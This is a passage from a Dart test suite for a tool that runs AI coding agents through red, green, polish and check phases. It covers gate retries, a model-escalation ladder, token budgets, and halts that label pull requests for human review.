        hasLength(1),
      );
      expect((await chainCommits(f)).where((c) => c.phase == 'goal'), isEmpty);
    },
  );

  test('a chain gate red only in tests gets one scoped fixer per failing '
      'package', () async {
    final gates = FakeGates()
      ..script['chain-gate'] = [false]
      ..failure['chain-gate'] = {
        'checks': {'test': false, 'lint': true, 'format': true},
        'failing_packages': {
          'packages/demo': ['answers 42'],
        },
      };
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    final code = await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: FakeGitHub(),
    ).run();
    expect(code, 0);
    final fixers = runner.calls.where((s) => s.role == 'fixer').toList();
    expect(fixers.map((s) => s.env['AGENT_KEY']), ['chain-gate/demo']);
    expect(fixers.single.prompt, contains('answers 42'));
    expect(fixers.single.env['AGENT_PACKAGES'], 'packages/demo');
    expect(gates.calls.where((c) => c.startsWith('chain-gate ')), hasLength(2));
  });

  test('preflight asks GitHub for the chain PRs once', () async {
    final gh = FakeGitHub();
    await chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: FakeGates(),
      gh: gh,
    ).run();

    final preflight = gh.calls.sublist(0, gh.calls.indexOf('createPr'));
    expect(preflight.where((c) => c == 'findPrs'), hasLength(1));
    expect(preflight, isNot(contains('findPr')));
  });

  group('the chain gate and its cache', () {
    Iterable<String> chainGates(FakeGates gates) =>
        gates.calls.where((c) => c.startsWith('chain-gate '));

    test('the first chain gate runs every package: --no-cache; a re-run '
        'after a fix may use the cache', () async {
      final gates = FakeGates()
        ..script['chain-gate'] = [false]
        ..failure['chain-gate'] = {
          'checks': {'test': false, 'lint': true, 'format': true},
          'failing_packages': {
            'packages/demo': ['answers 42'],
          },
        };
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      ).run();

      expect(code, 0);
      final calls = chainGates(gates).toList();
      expect(calls, hasLength(2));
      expect(calls.first, endsWith(' --no-cache'));
      expect(calls.last, isNot(contains('--no-cache')));
    });

    test(
      'a resumed run, which already ran the gate once, uses the cache',
      () async {
        final gates = FakeGates()
          ..script['chain-gate'] = List.filled(40, false, growable: true);
        final runner = FakeRunner((spec) => defaultAgent(f, spec));
        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: gates,
            gh: FakeGitHub(),
          ).run(),
          1,
        );
        expect(chainGates(gates).first, endsWith(' --no-cache'));
        gates.script['chain-gate']!.clear();
        gates.calls.clear();

        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: gates,
            gh: FakeGitHub(),
            retry: true,
          ).run(),
          0,
        );
        expect(chainGates(gates), isNotEmpty);
        expect(chainGates(gates), everyElement(isNot(contains('--no-cache'))));
      },
    );

    test(
      'the ledger records how many packages ran and how many were cached',
      () async {
        final gates = FakeGates()
          ..extra['chain-gate'] = {
            'packages_run': 1,
            'cached': ['packages/core', 'packages/other'],
          };
        await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: gates,
          gh: FakeGitHub(),
        ).run();

        final record = Ledger(paths.ledger('01')).read().firstWhere(
          (r) =>
              r['kind'] == 'gate' && '${r['gate']}'.startsWith('chain-gate '),
        );
        expect(record['packages_run'], 1);
        expect(record['packages_cached'], 2);
      },
    );

    test(
      'a verdict that differs only in what was cached is the same failure',
      () {
        GateOutcome verdict(List<String> cached) => GateOutcome(1, {
          'gate': 'chain-gate',
          'ok': false,
          'summary': 'failed: test',
          'cached': cached,
          'packages_run': 4 - cached.length,
        }, '');
        expect(
          verdict(const []).fingerprint,
          verdict(const ['packages/core']).fingerprint,
        );
      },
    );
  });

  group('polish', () {
    test(
      'a clean step runs one polish gate invocation, which verifies',
      () async {
        final gates = FakeGates();
        final code = await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: gates,
          gh: FakeGitHub(),
        ).run();

        expect(code, 0);
        expect(gates.calls.where((c) => c.startsWith('polish ')), [
          'polish topic 01-01 --then-verify',
          'polish topic 01-02 --then-verify',
        ]);
      },
    );

    test('a step with diagnostics gets the lint-fixer, then the separate '
        '--verify', () async {
      final gates = FakeGates()..script['polish'] = [false];
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();

      expect(code, 0);
      expect(runner.calls.where((s) => s.role == 'lint-fixer'), hasLength(1));
      expect(gates.calls.where((c) => c.startsWith('polish topic 01-01')), [
        'polish topic 01-01 --then-verify',
        'polish topic 01-01 --verify',
      ]);
    });
  });

  group('per-run budgets', () {
    test('every launch carries the run token limit', () async {
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        budgets: const Budgets(runTokens: 1234, phaseTokens: 100000),
      ).run();
      expect(runner.calls.map((s) => s.tokenLimit).toSet(), {1234});
    });

    test('a run over its budget twice halts as a step too big, without '
        'reaching Opus', () async {
      final gates = FakeGates()
        ..script['green'] = List.filled(6, false, growable: true);
      final runner = FakeRunner((spec) {
        if (spec.role == 'implementer') {
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'budget_exceeded',
            usage: const Usage(cacheRead: 600),
          );
        }
        return defaultAgent(f, spec);
      });
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
        log: log,
        budgets: const Budgets(runTokens: 500, phaseTokens: 100000),
      ).run();
      expect(code, isNot(0));
      final implementers = runner.calls.where((s) => s.role == 'implementer');
      expect(implementers, hasLength(2));
      expect(implementers.map((s) => s.model), everyElement('sonnet'));
      expect(log.join('\n'), contains('step too big'));
    });

    test('a phase stops launching once its token cap is spent', () async {
      final gates = FakeGates()
        ..script['green'] = List.filled(6, false, growable: true);
      final runner = FakeRunner((spec) {
        if (spec.role == 'implementer') {
          return AgentOutcome(
            sessionId: spec.sessionId,
            subtype: 'success',
            structured: const {'status': 'done', 'summary': '', 'notes': ''},
            usage: const Usage(cacheRead: 400),
          );
        }
        return defaultAgent(f, spec);
      });
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
        log: log,
        budgets: const Budgets(runTokens: 500, phaseTokens: 1000),
      ).run();
      expect(code, isNot(0));
      final limits = [
        for (final s in runner.calls)
          if (s.role == 'implementer') s.tokenLimit,
      ];
      expect(limits, [500, 500, 200]);
      expect(log.join('\n'), contains('step too big'));
    });

    test(
      'system_prompt: replace sends the base prompt and the role\'s',
      () async {
        final runner = FakeRunner((spec) => defaultAgent(f, spec));
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
          budgets: const Budgets(systemPrompt: 'replace'),
        ).run();
        final writer = runner.calls.first;
        expect(writer.replaceSystemPrompt, isTrue);
        expect(writer.systemPrompt, contains('headless'));
        expect(writer.systemPrompt, contains('# Role: test-writer'));
      },
    );

    test('a retry after a transient error gets only what is left of the '
        'phase budget', () async {
      var failed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer' && !failed) {
          failed = true;
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'error_during_execution',
            apiErrorStatus: 529,
            usage: const Usage(cacheRead: 400),
            calls: 1,
          );
        }
        return defaultAgent(f, spec);
      });
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        budgets: const Budgets(runTokens: 500, phaseTokens: 600),
      ).run();
      final writers = runner.calls.where(
        (s) => s.env['AGENT_KEY'] == '01-01/red',
      );
      expect(writers.map((s) => (s.resume, s.tokenLimit)), [
        (false, 500),
        (true, 200),
      ]);
    });

    test('a session that loaded MCP tools halts the run', () async {
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer') {
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'tool_leak',
          );
        }
        return defaultAgent(f, spec);
      });
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        log: log,
      ).run();
      expect(code, isNot(0));
      expect(runner.calls, hasLength(1));
      expect(log.join('\n'), contains('MCP'));
    });

    test('the ledger records each run\'s context and tool calls', () async {
      final runner = FakeRunner(
        (spec) => AgentOutcome(
          sessionId: spec.sessionId,
          subtype: 'success',
          structured: defaultAgent(f, spec).structured,
          calls: 4,
          firstContext: 9000,
          peakContext: 21000,
          tools: const {'Read': 2},
        ),
      );
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      final first = Ledger(paths.ledger('01')).agentRows.first;
      expect(first.calls, 4);
      expect(first.firstContext, 9000);
      expect(first.peakContext, 21000);
      expect(first.tools, {'Read': 2});
    });
  });

  test('five failed rungs halt with a report and label the PR', () async {
    final gates = FakeGates()
      ..script['red'] = List.filled(15, false, growable: true);
    final gh = FakeGitHub();
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    final code = await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: gh,
    ).run();
    expect(code, 1);
    expect(gh.events, contains('labels [agent:halted]'));
    expect(gh.events.any((e) => e.startsWith('comment ## ⛔')), isTrue);
    // Rung 5 is preceded by the read-only diagnosis.
    expect(runner.calls.map((s) => s.role), contains('diagnostician'));
    expect(
      runner.calls.where((s) => s.role == 'test-writer').last.model,
      'opus',
    );
    expect(File(paths.inProgress).existsSync(), isFalse);
  });

  group('the ladder', () {
    FakeRunner agents() => FakeRunner((spec) => defaultAgent(f, spec));

    Future<int> runWith(
      FakeRunner runner,
      FakeGates gates, {
      LadderConfig ladder = const LadderConfig(),
      Budgets budgets = const Budgets(),
      List<String>? log,
    }) => chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: FakeGitHub(),
      ladder: ladder,
      budgets: budgets,
      log: log,
    ).run();

    List<String> models(FakeRunner r, String role, String key) => [
      for (final s in r.calls)
        if (s.role == role && s.env['AGENT_KEY'] == key)
          '${s.model} ${s.effort}',
    ];

    List<Map<String, Object?>> noProgress() => [
      for (final r in Ledger(paths.ledger('01')).read())
        if (r['kind'] == 'no_progress') r,
    ];

    test('the test-writer starts at rung 2 when config says so', () async {
      final runner = agents();
      final code = await runWith(
        runner,
        FakeGates(),
        ladder: const LadderConfig(roles: {'test-writer': RoleRungs(start: 2)}),
      );
      expect(code, 0);
      expect(models(runner, 'test-writer', '01-01/red'), ['sonnet medium']);
      expect(models(runner, 'implementer', '01-01/green'), ['sonnet low']);
      final red = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == 'red');
      expect(red.trailers['Rung'], '2');
    });

    test('an identical failure twice skips the rest of the model, '
        'and the third halts as stuck', () async {
      final gates = FakeGates()
        ..identical.add('red')
        ..script['red'] = List.filled(15, false, growable: true);
      final runner = agents();
      final gh = FakeGitHub();
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: gh,
      ).run();
      expect(code, 1);
      expect(models(runner, 'test-writer', '01-01/red'), [
        'sonnet low',
        'sonnet low',
        'opus medium',
      ]);
      expect(runner.calls.map((s) => s.role), isNot(contains('diagnostician')));
      final halt = jsonDecode(
        File(paths.halt('01')).readAsStringSync(),
      ) as Map<String, Object?>;
      expect(halt['reason'], startsWith('stuck:'));
      expect(halt['reason'], contains('3 times'));
      expect(halt['exhausted'], isFalse);
      expect(halt['overridable'], isTrue);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        [for (final r in noProgress()) (r['action'], r['rung'])],
        [('skip', 1), ('halt', 4)],
      );
      expect(noProgress().map((r) => r['fingerprint']).toSet(), hasLength(1));
      expect(noProgress().first['key'], '01-01/red');
    });

    test('the attempt after a skip is told nothing changed, and may still '
        'pass', () async {
      final gates = FakeGates()
        ..identical.add('green')
        ..script['green'] = [false, false]
        ..failure['green'] = {'failing_tests': 3};
      final runner = agents();
      expect(await runWith(runner, gates), 0);
      expect(models(runner, 'implementer', '01-01/green'), [
        'sonnet low',
        'sonnet low',
        'opus medium',
      ]);
      final launches = runner.calls
          .where((s) => s.env['AGENT_KEY'] == '01-01/green')
          .toList();
      expect(launches[1].prompt, isNot(contains('changed nothing')));
      expect(launches[2].prompt, contains('changed nothing the gate can see'));
      final green = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == 'green');
      expect(green.trailers['Rung'], '4');
      expect(noProgress().single['action'], 'skip');
    });

    test('a gate that always answers alike costs three launches, not '
        'eleven', () async {
      final gates = FakeGates()
        ..identical.add('red')
        ..failure['red'] = {'summary': '4 planned case(s) missing'}
        ..script['red'] = List.filled(30, false, growable: true);
      final runner = agents();
      expect(await runWith(runner, gates), 1);
      expect(runner.calls.where((s) => s.role == 'test-writer'), hasLength(3));
    });

    test('with only one model there is nowhere to skip to: stuck at the '
        'second identical failure', () async {
      final gates = FakeGates()
        ..identical.add('green')
        ..script['green'] = List.filled(15, false, growable: true);
      final runner = agents();
      final code = await runWith(
        runner,
        gates,
        ladder: const LadderConfig(
          rungs: [Rung(1, 'sonnet', 'low'), Rung(2, 'sonnet', 'high')],
        ),
      );
      expect(code, 1);
      expect(models(runner, 'implementer', '01-01/green'), [
        'sonnet low',
        'sonnet low',
      ]);
      final halt = jsonDecode(
        File(paths.halt('01')).readAsStringSync(),
      ) as Map<String, Object?>;
      expect(halt['reason'], startsWith('stuck:'));
      expect(noProgress().single['action'], 'halt');
    });

    test('failures that differ each time climb every rung, with the '
        'diagnosis before the last', () async {
      final gates = FakeGates()
        ..script['green'] = List.filled(15, false, growable: true);
      final runner = agents();
      expect(await runWith(runner, gates), 1);
      expect(models(runner, 'implementer', '01-01/green'), [
        'sonnet low',
        'sonnet low',
        'sonnet medium',
        'sonnet medium',
        'sonnet high',
        'sonnet high',
        'opus medium',
        'opus medium',
        'opus high',
        'opus high',
      ]);
      final roles = runner.calls.map((s) => s.role).toList();
      expect(roles.where((r) => r == 'diagnostician'), hasLength(1));
      final at = roles.indexOf('diagnostician');
      expect(
        roles.sublist(0, at).where((r) => r == 'implementer'),
        hasLength(8),
      );
      expect(
        roles.sublist(at + 1).where((r) => r == 'implementer'),
        hasLength(2),
      );
      expect(noProgress(), isEmpty);
    });

    test('a role with max_rung 2 halts after rung 2', () async {
      final gates = FakeGates()
        ..script['green'] = List.filled(15, false, growable: true);
      final runner = agents();
      final code = await runWith(
        runner,
        gates,
        ladder: const LadderConfig(roles: {'implementer': RoleRungs(max: 2)}),
      );
      expect(code, 1);
      expect(models(runner, 'implementer', '01-01/green'), [
        'sonnet low',
        'sonnet low',
        'sonnet medium',
        'sonnet medium',
      ]);
      final halt = jsonDecode(
        File(paths.halt('01')).readAsStringSync(),
      ) as Map<String, Object?>;
      expect(halt['reason'], contains('after the last rung (rung 2)'));
      expect(halt['exhausted'], isTrue);
    });

    test('a ladder of one rung runs no diagnosis', () async {
      final gates = FakeGates()
        ..script['green'] = List.filled(15, false, growable: true);
      final runner = agents();
      final code = await runWith(
        runner,
        gates,
        ladder: const LadderConfig(
          roles: {'implementer': RoleRungs(start: 3, max: 3)},
        ),
      );
      expect(code, 1);
      expect(models(runner, 'implementer', '01-01/green'), [
        'sonnet high',
        'sonnet high',
      ]);
      expect(runner.calls.map((s) => s.role), isNot(contains('diagnostician')));
    });
  });

  test(
    'wrap-up commits the run notes, halts of earlier runs included',
    () async {
      final gates = FakeGates()
        ..script['red'] = List.filled(10, false, growable: true);
      ChainRun run() => chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      );
      expect(await run().run(), 1);
      await f.git(['add', '.']);
      await f.git([
        'commit',
        '-q',
        '-m',
        'fix by hand\n\nAgent-Topic: topic\nAgent-Chain: 01\nAgent-Step: 01-01\nAgent-Phase: human',
      ]);
      gates.script['red'] = [true];
      expect(await run().run(), 0);

      const runs = 'docs/specs/topic/runs';
      final wrapup = (await chainCommits(f)).last;
      expect(wrapup.phase, 'wrapup');
      expect(
        (await f.git(['show', '--name-only', '--format=', wrapup.sha]))
            .split('\n'),
        containsAll([
          '$runs/chain-01.md',
          '$runs/chain-01/01-01-red.md',
          '$runs/chain-01/halt-01-01-red.md',
          '$runs/assets/chain-01.jsonl',
        ]),
      );
      expect(
        f.ws.read('$runs/chain-01.md'),
        allOf(contains('gate_failures: 10'), contains('halts: 1')),
      );
    },
  );

  group('a characterize step', () {
    const failingCase =
        'packages/demo/test/answer_01_01_test.dart: "answers 42"';

    setUp(() async {
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile(id: '01-01', tdd: 'characterize', stubs: ''),
      );
      await f.git(['commit', '-qam', 'characterize']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
    });

    List<AgentSpec> calls(FakeRunner r, String role, [String step = '01-01']) =>
        [
          for (final c in r.calls)
            if (c.role == role && c.env['AGENT_STEP'] == step) c,
        ];

    FakeGates failingRed() => FakeGates()
      ..script['red'] = [false, false, false]
      ..failure['red'] = {
        'summary': 'characterize: 1 planned case(s) fail: $failingCase',
        'characterize_failing': [failingCase],
      };

    test('goes from red to polish without launching an implementer '
        '(A47)', () async {
      final gates = FakeGates();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-01') c.phase,
      ];
      expect(phases, ['red', 'polish', 'done']);
      expect(calls(runner, 'implementer'), isEmpty);
      expect(gates.calls, isNot(contains('green topic 01-01')));
      expect(calls(runner, 'implementer', '01-02'), isNotEmpty);

      final brief = calls(runner, 'test-writer').single.prompt;
      expect(brief, contains('**finding**'));
      expect(brief, contains('pubspec.yaml'));
      expect(brief, isNot(contains('agentctl.dart red')));
      final strict = calls(runner, 'test-writer', '01-02').single.prompt;
      expect(strict, contains('pubspec.yaml'));
      expect(strict, contains('agentctl.dart red topic 01-02'));
    });

    test('a failing characterize case halts the chain with its output and '
        'no implementer (A48)', () async {
      final runner = FakeRunner(
        (spec) => spec.role == 'test-writer'
            ? result(spec, {
                'status': 'blocked',
                'summary': '',
                'notes': 'a case fails',
              })
            : defaultAgent(f, spec),
      );
      final log = <String>[];
      final gh = FakeGitHub();
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: failingRed(),
        gh: gh,
        log: log,
      ).run();
      expect(code, 1);
      expect(log.join('\n'), contains('01-01/red'));
      expect(log.join('\n'), contains('answers 42'));
      expect(calls(runner, 'test-writer'), hasLength(1), reason: 'no retry');
      expect(calls(runner, 'implementer'), isEmpty);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(File(paths.inProgress).existsSync(), isFalse);
    });

    test('a failing characterize case halts even when the test-writer reports '
        'done (A48)', () async {
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: failingRed(),
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      expect(calls(runner, 'test-writer'), hasLength(1), reason: 'no ladder');
      expect(calls(runner, 'implementer'), isEmpty);
      expect(calls(runner, 'diagnostician'), isEmpty);
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-01') c.phase,
      ];
      expect(phases, isNot(contains('red')));
    });

    test('a resumed characterize step after red does not launch the '
        'implementer (A47)', () async {
      final gates = FakeGates()
        ..script['polish'] = List.filled(40, false, growable: true);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
        ).run(),
        1,
        reason: 'halts in polish, after the red commit',
      );
      await f.git(['add', '-A']);
      await f.git([
        'commit',
        '-q',
        '-m',
        'fix by hand\n\nAgent-Topic: topic\nAgent-Chain: 01\nAgent-Step: 01-01\nAgent-Phase: human',
      ]);
      gates.script['polish']!.clear();
      runner.calls.clear();
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
        ).run(),
        0,
      );
      expect(calls(runner, 'implementer'), isEmpty);
      expect(calls(runner, 'test-writer'), isEmpty);
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-01') c.phase,
      ];
      expect(phases, ['red', 'human', 'polish', 'done']);
    });
  });

  test('a red check gets the fixer and a check-fix commit', () async {
    final gates = FakeGates()
      ..script['check'] = [false]
      ..failure['check'] = {
        'missing_cases': ['packages/demo/test/a_test.dart: "answers 42"'],
        'outside_packages': <String>[],
        'forbidden': <String>[],
        'undeclared_images': <String>[],
        'test_drift': <String>[],
      };
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    final code = await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: FakeGitHub(),
    ).run();
    expect(code, 0);
    final fixer = runner.calls.firstWhere(
      (s) => s.env['AGENT_KEY'] == '01-01/check',
    );
    expect(fixer.role, 'fixer');
    expect(fixer.prompt, contains('answers 42'));
    final phases = [
      for (final c in await chainCommits(f))
        if (c.step == '01-01') c.phase,
    ];
    expect(phases, ['red', 'green', 'polish', 'check-fix', 'done']);
  });

  group('the token budget', () {
    // Each fake agent uses 150 tokens; the budget is 10 × the median.
    void budget(int median) => File(p.join(paths.dir, 'history.jsonl'))
      ..createSync(recursive: true)
      ..writeAsStringSync('{"tokens":$median}\n{"tokens":$median}\n');

    test('lets the agent that crosses it finish its phase and halts before '
        'the next launch', () async {
      budget(30);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      final phases = [
        for (final c in await chainCommits(f)) '${c.step ?? '-'}/${c.phase}',
      ];
      expect(phases, contains('01-02/red'));
      expect(runner.calls.where((s) => s.role == 'implementer'), hasLength(1));
    });

    test('keeps a finished review when it halts before the skeptic', () async {
      budget(60);
      final runner = FakeRunner((spec) {
        if (spec.role == 'spec-reviewer') {
          return result(spec, {
            'findings': [
              {
                'title': 'off by one',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'convention',
                'package': 'packages/demo',
                'body': 'b',
                'spec_ref': '',
              },
            ],
          });
        }
        if (spec.role == 'skeptic') {
          return verdicts(spec, refuteAll: true);
        }
        return defaultAgent(f, spec);
      });
      ChainRun run({bool retry = false}) => chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        retry: retry,
      );
      expect(await run().run(), 1);
      expect(runner.calls.map((s) => s.role), isNot(contains('skeptic')));
      final reviewed = [
        for (final s in runner.calls)
          if (s.role == 'spec-reviewer') s.env['AGENT_KEY'],
      ];
      expect(reviewed, isNotEmpty);
      File(p.join(paths.dir, 'history.jsonl')).deleteSync();
      // The budget lives outside the repository, so only RETRY sees the change.
      runner.calls.clear();
      expect(await run(retry: true).run(), 0);
      expect(runner.calls.map((s) => s.role), contains('skeptic'));
      expect(
        runner.calls.map((s) => s.env['AGENT_KEY']),
        isNot(anyOf([for (final k in reviewed) contains(k)])),
        reason: 'those step reviews finished before the halt',
      );
    });
  });

  group('a gate that fails on pub.dev', () {
    const offline = {
      'details': {
        'test':
            "SocketException: Failed host lookup: 'pub.dev' "
            '(Temporary failure in name resolution)',
      },
    };

    test('runs again after resolving dependencies, without a fixer', () async {
      final gates = FakeGates()
        ..script['chain-gate'] = [false, true]
        ..failure['chain-gate'] = offline;
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
        log: log,
      ).run();
      expect(code, 0);
      expect(
        gates.calls.where((c) => c.startsWith('chain-gate ')),
        hasLength(2),
      );
      expect(runner.calls.where((s) => s.role == 'fixer'), isEmpty);
      expect(log.join('\n'), contains('infrastructure'));
    });

    test('halts when it fails on pub.dev again, without a fixer', () async {
      final gates = FakeGates()
        ..script['chain-gate'] = [false, false]
        ..failure['chain-gate'] = offline;
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      expect(runner.calls.where((s) => s.role == 'fixer'), isEmpty);
    });

    test('a test failure without pub.dev in it still gets the fixer', () async {
      final gates = FakeGates()..script['chain-gate'] = [false];
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      expect(runner.calls.where((s) => s.role == 'fixer'), hasLength(1));
    });
  });

  group('a gate dispute from a non-implementer', () {
    AgentOutcome disputing(AgentSpec spec) => result(spec, {
      'status': 'test_dispute',
      'summary': 'the gate misreads the test',
      'notes': 'scanner cannot see a typed fuzzProperty',
    });

    test(
      'halts when the next rung disputes too, without climbing further',
      () async {
        final gates = FakeGates()
          ..script['check'] = List.filled(10, false, growable: true);
        final runner = FakeRunner(
          (spec) =>
              spec.role == 'fixer' ? disputing(spec) : defaultAgent(f, spec),
        );
        final log = <String>[];
        final code = await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
          log: log,
        ).run();
        expect(code, 1);
        expect(runner.calls.where((s) => s.role == 'fixer'), hasLength(2));
        expect(
          runner.calls.map((s) => s.role),
          isNot(contains('diagnostician')),
        );
        expect(log.join('\n'), contains('two agents in a row dispute'));
      },
    );

    test(
      'climbs on after one dispute and the next agent may still pass',
      () async {
        final gates = FakeGates()..script['check'] = [false, false, true];
        var disputed = false;
        final runner = FakeRunner((spec) {
          if (spec.role == 'fixer' && !disputed) {
            disputed = true;
            return disputing(spec);
          }
          return defaultAgent(f, spec);
        });
        final code = await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
        ).run();
        expect(code, 0);
        final fixers = runner.calls.where((s) => s.role == 'fixer').toList();
        expect(fixers, hasLength(2));
        expect(fixers.last.prompt, contains('scanner cannot see a typed'));
      },
    );
  });

  test('a check failure outside the step halts without an agent', () async {
    final gates = FakeGates()
      ..script['check'] = [false]
      ..failure['check'] = {
        'missing_cases': <String>[],
        'outside_packages': ['A apps/smriti/lib/x.dart'],
        'forbidden': <String>[],
        'undeclared_images': <String>[],
        'test_drift': <String>[],
      };
    final gh = FakeGitHub();
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    final code = await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: gh,
    ).run();
    expect(code, 1);
    expect(gh.events, contains('labels [agent:halted]'));
    expect(
      runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/check'),
      isEmpty,
    );
  });

  for (final key in ['lost_cases', 'weakened_tests']) {
    test('$key halts the run without an agent (A25, A26, A29)', () async {
      final gates = FakeGates()
        ..script['check'] = [false]
        ..failure['check'] = {
          'missing_cases': <String>[],
          'outside_packages': <String>[],
          'forbidden': <String>[],
          'undeclared_images': <String>[],
          'test_drift': <String>[],
          key: ['x'],
        };
      final gh = FakeGitHub();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: gh,
      ).run();
      expect(code, 1);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/check'),
        isEmpty,
      );
    });
  }

  group('the green gate of a strict step', () {
    setUp(() async {
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile2(fields: {'tests': '', 'stubs': '', 'verify': '["true"]'}),
      );
      f.write('packages/demo/test/pinned_test.dart', 'void main() {}\n');
      f.write('packages/other/test/other_test.dart', 'void main() {}\n');
      await f.git(['add', '-A']);
      await f.git([
        'commit',
        '-qm',
        'test(demo): 01-01 red\n\nAgent-Topic: topic\nAgent-Step: 01-01\n'
            'Agent-Phase: red',
      ]);
    });

    Future<List<Object?>> testEdits() async {
      final r = await green(
        await StepContext.load(f.ws, 'topic', '01-01', git: gitFor(f.ws)),
      );
      return r.data['test_edits']! as List<Object?>;
    }

    test('ignores test changes outside its packages, such as a merge from '
        'dev', () async {
      f.write('packages/other/test/other_test.dart', 'void main() {} //\n');
      expect(await testEdits(), isEmpty);
    });

    test('(guard) still freezes the tests of its own packages', () async {
      f.write('packages/demo/test/pinned_test.dart', 'void main() {} //\n');
      expect(await testEdits(), ['M packages/demo/test/pinned_test.dart']);
    });
  });

  group('a refactor step', () {
    setUp(() async {
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile2(
          fields: {
            'tdd': 'refactor',
            'tests': '',
            'stubs': '',
            'verify': '["true"]',
          },
        ),
      );
      await f.git(['commit', '-qam', 'refactor']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
    });

    List<AgentSpec> calls(FakeRunner r, String role, [String step = '01-01']) =>
        [
          for (final c in r.calls)
            if (c.role == role && c.env['AGENT_STEP'] == step) c,
        ];

    Future<(FakeRunner, FakeGates)> run() async {
      final gates = FakeGates();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      return (runner, gates);
    }

    test('a refactor step skips red and runs green, polish and check '
        '(A24)', () async {
      final (runner, gates) = await run();
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-01') c.phase,
